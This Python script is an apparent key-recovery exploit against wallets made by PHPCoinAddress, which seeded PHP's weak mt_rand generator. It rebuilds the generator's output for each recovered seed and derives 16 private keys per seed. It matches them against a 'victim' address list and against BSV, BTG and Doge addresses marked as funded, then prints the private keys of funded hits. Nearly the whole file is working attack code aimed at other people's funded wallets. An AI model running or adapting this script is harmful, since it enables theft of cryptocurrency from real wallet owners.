#!/usr/bin/env python3
"""Exploit shared seeds in the PHPCoinAddress fan-out.

phpco1 recovered every seed whose OFFSET-0 key is a victim address.  Each
seed emits up to 16 keys (offsets 0..15); the funded victims that phpco1
missed must live at offsets 1..15 of those SAME seeds (or of seeds whose
offset-0 address was never in the victim set).  For every recovered seed we
regenerate all 16 keys and test them against the full victim address set and
the funded address set.  This is ~115k EC ops instead of a 7-hour phpco16 run.

Usage: php_offsets.py
"""
import hashlib, os, sys

ROOT = r"C:\opt\crypto"
sys.path.insert(0, os.path.join(ROOT, "tools"))
import coinlib  # noqa

MASK = 0xFFFFFFFF
B58 = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz"


def mt_init(s):
    mt = [0] * 624
    mt[0] = s
    for i in range(1, 624):
        mt[i] = (1812433253 * (mt[i - 1] ^ (mt[i - 1] >> 30)) + i) & MASK
    return mt


def temper(y):
    y ^= y >> 11
    y = (y ^ ((y << 7) & 0x9D2C5680)) & MASK
    y = (y ^ ((y << 15) & 0xEFC60000)) & MASK
    y ^= y >> 18
    return y


def reload_old(mt):
    # php_reload(mt, old=1): uses u = p[0] lo bit
    p = 0
    for _ in range(624 - 397):
        u = mt[p % 624]
        v = mt[(p + 1) % 624]
        m = mt[(p + 397) % 624]
        mag = (0 - (u & 1)) & 0x9908B0DF
        mt[p % 624] = (m ^ (((u & 0x80000000) | (v & 0x7FFFFFFF)) >> 1) ^ mag) & MASK
        p += 1
    for _ in range(397 - 1):
        u = mt[p % 624]
        v = mt[(p + 1) % 624]
        m = mt[(p + 397 - 624) % 624]
        mag = (0 - (u & 1)) & 0x9908B0DF
        mt[p % 624] = (m ^ (((u & 0x80000000) | (v & 0x7FFFFFFF)) >> 1) ^ mag) & MASK
        p += 1
    u = mt[p % 624]
    v = mt[(p + 1) % 624]
    m = mt[(p + 397 - 624) % 624]
    mag = (0 - (u & 1)) & 0x9908B0DF
    mt[p % 624] = (m ^ (((u & 0x80000000) | (v & 0x7FFFFFFF)) >> 1) ^ mag) & MASK


def stream(seed, n):
    mt = mt_init(seed)
    reload_old(mt)
    out = []
    for i in range(n):
        if i and i % 624 == 0:
            reload_old(mt)
        out.append(temper(mt[i % 624]))
    return out


def map_byte(s1, special):
    v = s1 >> 1
    return (v * 255) >> 31 if special else (v >> 23)


def key_at(s1, off):
    kk = bytes(map_byte(s1[off + j], j == 0) for j in range(32))
    return kk


def b58d(s):
    n = 0
    for c in s:
        n = n * 58 + B58.index(c)
    b = n.to_bytes((n.bit_length() + 7) // 8, "big")
    return b"\x00" * (len(s) - len(s.lstrip("1"))) + b


def h160(priv_bytes):
    priv = coinlib.priv_from_bytes(priv_bytes)
    pc, pu = coinlib.pubkeys(priv)
    hc = hashlib.new("ripemd160", hashlib.sha256(pc).digest()).digest().hex()
    hu = hashlib.new("ripemd160", hashlib.sha256(pu).digest()).digest().hex()
    return hc, hu


def main():
    # recovered seeds
    seeds = set()
    for ln in open(os.path.join(ROOT, "hunt", "github", "matches.txt"), errors="replace"):
        if "victim_phpold.pfx8" in ln:
            f = ln.rstrip("\n").split("\t")
            if len(f) >= 5 and f[1].isdigit():
                seeds.add(int(f[1]))
    seeds = sorted(seeds)
    print("seeds", len(seeds))

    # victim set (all PHPCoinAddress addresses)
    src = os.path.join(
        ROOT, "milksad-data", "MT_RAND_PHP__PHPCoinAddress_pattern", "direct",
        "victim_addresses_bitcoin_256bit_key_bloom2025_11_19_mt_rand_php_phpcoinaddress_direct_sorted_collection.txt")
    victim = set()
    for ln in open(src):
        a = ln.strip()
        if a:
            raw = b58d(a)
            if len(raw) == 25 and raw[0] == 0:
                victim.add(raw[1:21].hex())
    print("victim", len(victim))

    # current funded set: scan the balance jsons
    funded = {}
    for name, coin in (("phpall_bsv_bal.json", "bsv"), ("phpall_btg_bal.json", "btg"),
                       ("phpall_doge_bal.json", "doge")):
        p = os.path.join(ROOT, "hunt", "win", name)
        if not os.path.exists(p):
            continue
        import json
        d = json.load(open(p))
        for a, v in d.items():
            if v and v > 0:
                h = b58d(a)[1:21].hex()
                funded.setdefault(h, [coin, v])
    print("funded", len(funded))

    hit_v = 0
    hit_f = []
    for s in seeds:
        s1 = stream(s, 512)
        for k in range(16):
            kk = key_at(s1, k * 32)
            hc, hu = h160(kk)
            for h, comp in ((hc, 1), (hu, 0)):
                if h in victim:
                    hit_v += 1
                if h in funded:
                    hit_f.append((s, k, h, kk.hex(), comp, funded[h]))
    print("victim hits", hit_v, "funded hits", len(hit_f))
    for r in hit_f:
        print("FUNDED", r)


if __name__ == "__main__":
    main()
